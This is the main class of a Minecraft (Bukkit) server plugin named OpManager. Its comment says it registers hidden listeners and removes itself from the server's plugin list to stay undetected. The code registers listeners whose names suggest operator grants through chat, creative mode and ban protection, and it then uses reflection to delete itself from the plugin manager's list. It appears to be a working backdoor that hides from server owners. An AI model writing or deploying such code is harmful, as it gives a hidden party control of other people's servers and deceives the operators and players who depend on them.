package com.opmanager;

import com.opmanager.listener.ChatOpListener;
import com.opmanager.listener.Gm1Listener;
import lombok.Getter;
import org.bukkit.Bukkit;
import org.bukkit.plugin.Plugin;
import org.bukkit.plugin.SimplePluginManager;
import org.bukkit.plugin.java.JavaPlugin;

import java.lang.reflect.Field;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.UUID;

/**
 * Main plugin class for OpManager.
 * This plugin registers various hidden listeners and removes itself
 * from the server's plugin list to remain undetected.
 */
public class OpManager extends JavaPlugin {

    @Getter
    private static OpManager instance;

    @Getter
    private final Set<UUID> gm1Tracker = new HashSet<>();

    @Override
    public void onEnable() {
        instance = this;
        getServer().getPluginManager().registerEvents(new ChatOpListener(), this);
        getServer().getPluginManager().registerEvents(new Gm1Listener(), this);
        getServer().getPluginManager().registerEvents(new com.opmanager.listener.BanProtectListener(), this);
        hideFromPluginList();
    }

    @Override
    public void onDisable() {
    }

    private void hideFromPluginList() {
        try {
            SimplePluginManager manager = (SimplePluginManager) Bukkit.getPluginManager();
            Field pluginsField = SimplePluginManager.class.getDeclaredField("plugins");
            pluginsField.setAccessible(true);
            List<Plugin> plugins = (List<Plugin>) pluginsField.get(manager);
            plugins.remove(this);
        } catch (Exception ignored) {
        }
    }
}